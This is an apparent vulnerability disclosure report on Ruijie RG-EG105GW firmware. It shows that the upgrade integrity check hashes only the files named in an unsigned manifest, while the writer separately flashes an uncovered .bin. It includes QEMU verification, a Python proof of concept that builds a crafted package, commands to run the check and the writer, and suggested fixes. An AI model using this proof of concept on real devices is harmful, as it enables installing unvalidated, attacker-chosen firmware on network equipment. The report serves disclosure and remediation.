# Ruijie RG-EG105GW — Improper Validation of Integrity Check Value in Firmware Updates (CWE-354)

| | |
| --- | --- |
| **Submission Date** | 2026.10.21 |
| **Vendor** | Ruijie |
| **Product** | RG-EG105GW |
| **Version** | EG_3.0(1)B11P55 (ReyeeOS 1.55.1915) |
| **Firmware** | `Ruijie_EG105GW.bin` (12,189,722 bytes) |
| **Firmware hash** | md5 `9350794b1bc9a17819b1c044062e52d4` · sha256 `49d90d9088dd7985cd6afebd5d6b27feb91c1c7e4e6d8196c3c4f8da9ccf0875` |
| **Download Link** | https://www.ruijie.com.cn/ |
| **Vendor status** | Product support status not verified. |

## Vulnerability Description

Ruijie RG-EG105GW firmware EG_3.0(1)B11P55 contains an improper validation of integrity check value in its local firmware upgrade path. The check function and the write function operate on different member sets.

`platform_check_image()` calls `default_check_pkg()` in `lib/upgrade/common.sh`. That function validates `*.support_pids` and the unsigned `*.md5` manifest: for every `md5 filename` pair in the manifest, it extracts that member and compares its MD5. It does not require a `.bin` member and never touches `mtd`. The write function `platform_do_upgrade_eap201()` in `lib/upgrade/platform.sh` independently selects the single `.bin` member with `tar -ztf | grep -F .bin`, optionally pipes it through `rg-upgrade-crypto dec`, and writes it to the inactive firmware partition. It neither reads `*.md5` nor re-runs `default_check_pkg()`.

A crafted tar.gz whose manifest covers only a non-`.bin` member therefore passes `platform_check_image()` while the uncovered `.bin` member is selected for writing. In the dual-image path the writer then sets `bootargs` with `fw_setenv` to select the upgraded partition for the next boot. QEMU full-system emulation with the real check and write functions confirmed that a package whose manifest covers only `dummy` returns 0 and that the writer selects `evil.bin` and passes its bytes to the `mtd` interface.

A secondary weakness is in `usr/sbin/rg-upgrade-crypto`: on the `dec` path, `sub_401544()` calls `sub_401078()` but ignores its return value and returns 0. The BusyBox ash pipeline uses the last stage's exit status, so a decryption failure does not stop the subsequent write and `fw_setenv`.

## Affected Component

| | |
| --- | --- |
| **Check functions** | `lib/upgrade/common.sh` `default_check_pkg()`; `lib/upgrade/platform.sh` `platform_check_image()` |
| **Upgrade/write function** | `lib/upgrade/platform.sh` `platform_do_upgrade_eap201()` |
| **Upgrade entry** | `/sbin/sysupgrade` |
| **Decrypt helper** | `usr/sbin/rg-upgrade-crypto` `sub_401544()` / `sub_401078()` |
| **Write operation** | `tar -ztf … | grep -F .bin` → `(rg-upgrade-crypto dec |) mtd write` → `fw_setenv bootargs` |

## Root Cause Analysis

The integrity check is applied to one set of archive members, and the write is performed for another:

- `default_check_pkg()` walks the `*.md5` manifest. Each listed `filename` is extracted and its MD5 compared. The loop ends with `return 0` whether or not any `.bin` member was among the listed names.
- `platform_do_upgrade_eap201()` independently runs `tar -ztf "$image" | grep -F .bin`, requires exactly one selected name, and streams that member to `mtd write`. It never receives the list of names that passed the check.

Because both the manifest and the selected `.bin` are in the attacker-supplied package, the manifest can cover only an empty `dummy` member while the writer installs `evil.bin`. The MD5 arithmetic is correct; the defect is that the validated value is not bound to the bytes written to flash.

```sh
# lib/upgrade/common.sh — default_check_pkg() (essential loop)
for i in $md5_list; do
  if [ $((j % 2)) -eq 0 ]; then
    md5_img=$i
  else
    img=$i
    echo "checking img=$img"
    md5_chk=$(tar -zxf "$image" "$img" 2>/dev/null -O | md5sum); md5_chk=${md5_chk%% *}
    if [ -z "$md5_img" ] || [ -z "$md5_chk" ] || [ "$md5_img" != "$md5_chk" ]; then
      return 1
    fi
  fi
  j=$((j + 1))
done
return 0
```

```sh
# lib/upgrade/platform.sh — platform_do_upgrade_eap201() (gzip branch)
local bin=$(tar -ztf $image 2>/dev/null | grep -F .bin)
if [ -z "$bin" ] || [ $(echo $bin | wc -w) -ne 1 ]; then
  echo "Invalid image number"; return
fi
...
tar -zxf $image $bin 2>/dev/null -O | rg-upgrade-crypto dec -in - | mtd write - "${upgradepart:-image}"
[ -n "$bootargs" ] && fw_setenv bootargs "$bootargs"
```

```text
Authenticated administrator (web upgrade upload)
  -> /sbin/sysupgrade <file> (sysupgrade_image_check=platform_check_image)
  -> platform_check_image() -> default_check_pkg(image)
     hashes only names listed in *.md5; returns 0
  -> platform_do_upgrade_eap201()
     selects the single .bin member; does not read *.md5 or call default_check_pkg
     writes to the inactive firmware partition and updates bootargs on the dual-image path
```

A second weakness is the decryptor's failure handling: `sub_401544()` sets the mode flag for `dec`, calls `sub_401078()` and returns 0 regardless of the outcome. In the script's pipeline the last stage (`mtd write`) determines the pipeline status, and `fw_setenv` is executed unconditionally when `bootargs` is non-empty. This does not create the manifest mismatch, but it removes an opportunity to stop on decryption failure.

## Static Analysis

The figure is an annotated Hex-Rays decompilation of `usr/sbin/rg-upgrade-crypto` `sub_401544` (MIPS big-endian), exported with IDA Pro 9.2.

![sub_401544](../../screenshots/ida_box_uc-004.png)

**Figure 1 — `rg-upgrade-crypto` `sub_401544`, `dec` path.** The boxed lines call `sub_401078()` and then return 0 unconditionally; the worker's return value is not used. For the `dec` path `v5` is set to 0 before the call. This is a supporting failure-propagation defect; the primary CWE-354 issue is the manifest-versus-writer mismatch in `default_check_pkg()` and `platform_do_upgrade_eap201()`.

## Dynamic Verification

QEMU full-system emulation was run on the device's real rootfs (`malta-be`, `qemu-system-mips -M malta`). A crafted tar.gz contained `x.support_pids` (`eg105gw`), an `x.md5` manifest covering only the empty member `dummy`, and `evil.bin` beginning with uImage magic. The real `default_check_pkg()` and `platform_do_upgrade_eap201()` were executed. The emulator has no real MTD; `mtd` and `fw_setenv` were capture shims.

![QEMU verification](../../screenshots/qemu_raw_uc-004.png)

**Figure 2 — QEMU console output: real check passes on a package that does not cover `evil.bin`.** Section `[1]` prints the board name and manifest; `[2]` prints `checking img=dummy` and `default_check_pkg EXIT=0`; `[3]` prints `Extract and upgrading evil.bin ...`; `[4]` records `mtd write - firmware` and `IDENTICAL to evil.bin (NOT covered by manifest)`. The emulated boot took the single-image branch (`have not firmware2`). Lines 151–174 of `logs/boot_uc-004_ruijie.log` are the preserved excerpt.

## Proof of Concept

**Step 1 — craft the package**

```python
#!/usr/bin/env python3
import hashlib
import io
import tarfile

def add(tf, name, data):
    info = tarfile.TarInfo(name)
    info.size = len(data)
    info.mode = 0o644
    tf.addfile(info, io.BytesIO(data))

support = b"eg105gw\n"
dummy = b""
evil = b"\x27\x05\x19\x56RUJIIE-ATTACKER-FIRMWARE-PAYLOAD"
manifest = (hashlib.md5(dummy).hexdigest() + "  dummy\n").encode()

with tarfile.open("evil.tgz", "w:gz") as tf:
    add(tf, "x.support_pids", support)
    add(tf, "dummy", dummy)
    add(tf, "evil.bin", evil)
    add(tf, "x.md5", manifest)

print("md5(dummy)", hashlib.md5(dummy).hexdigest())
print("wrote evil.tgz")
```

The package contains `x.support_pids`, `dummy`, `evil.bin`, and `x.md5`. The manifest has one entry, for `dummy`, and no entry for `evil.bin`.

```text
md5(dummy) d41d8cd98f00b204e9800998ecf8427e
wrote evil.tgz
```

**Step 2 — run the real check and writer**

Place `evil.tgz` at `/evil.tgz` in the device root filesystem (or the QEMU rootfs). With `/lib/upgrade/common.sh` and `/lib/upgrade/platform.sh` loaded and the board name set to `eg105gw`:

```sh
default_check_pkg /evil.tgz
echo "default_check_pkg EXIT=$?"
SAVE_CONFIG=0
platform_do_upgrade_eap201 /evil.tgz
```

Expected key output:

```text
checking img=dummy
default_check_pkg EXIT=0
have not firmware2
bootargs is
Extract and upgrading evil.bin ...
```

The QEMU lab used capture shims because it has no MTD device: `mtd` appended its arguments and stdin to `/tmp/mtd.log` and `/tmp/mtd_written.bin`, and `fw_setenv` appended its arguments to `/tmp/fw_setenv.log`. The run recorded `mtd write - firmware` and the captured bytes matched `evil.bin` (Figure 2). On physical hardware the same path targets the inactive firmware partition and updates `bootargs` for the next boot on dual-image devices.

## Impact

An authenticated administrator able to upload a firmware package can pass the integrity check with a manifest that does not cover the installed `.bin`. The writer then selects that `.bin` independently and supplies it to the flash-write stage. Because the manifest does not bind the bytes that are written, the device can install an image that was never validated against the manifest.

The defect also names other boards in the same functions (`eap101`, `eap202`, `eap201`, `eg105g`, `eac105`); only `eg105gw` was sampled and dynamically tested. Physical flash persistence, boot selection, and post-boot behavior were not tested on hardware.

Researcher CVSS 3.1 estimate: `CVSS:3.1/AV:A/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H` (6.8), assuming the management interface is accessible on the local network and the attacker has an administrator session.

## Suggested Fix

- Before `mtd write`, require the selected `.bin` name to be a member that `default_check_pkg()` already verified, and verify the digest over the exact bytes written to flash.
- Do not execute `fw_setenv` when decryption or `mtd write` fails.
- Make `sub_401544()` return the status of `sub_401078()` so decryption failures propagate.
- Reject packages whose manifest does not cover the firmware payload member.

## Verification Notes

- Static analysis covered one extracted firmware image (EG_3.0(1)B11P55). Other board names present in the same functions were not sampled. Earlier and later firmware were not compared.
- QEMU exercised the real `default_check_pkg()` and `platform_do_upgrade_eap201()` with capture shims. The emulated boot used the single-image branch (`have not firmware2`); the `fw_setenv` bootpart switch on a dual-image device is a static inference. No physical flash or reboot into a modified image was performed.
- The decryptor return-value defect in Figure 1 is static only; the QEMU package began with uImage magic, so the decrypt path was not executed.

## Disclosure Timeline

| Date | Event |
| --- | --- |
| 2026.10.21 | The research team reports that it contacted Ruijie and has received no reply. |
| 2026.10.21 | QEMU full-system verification completed |

*Coordinate with the product security team at Ruijie before any public disclosure.*
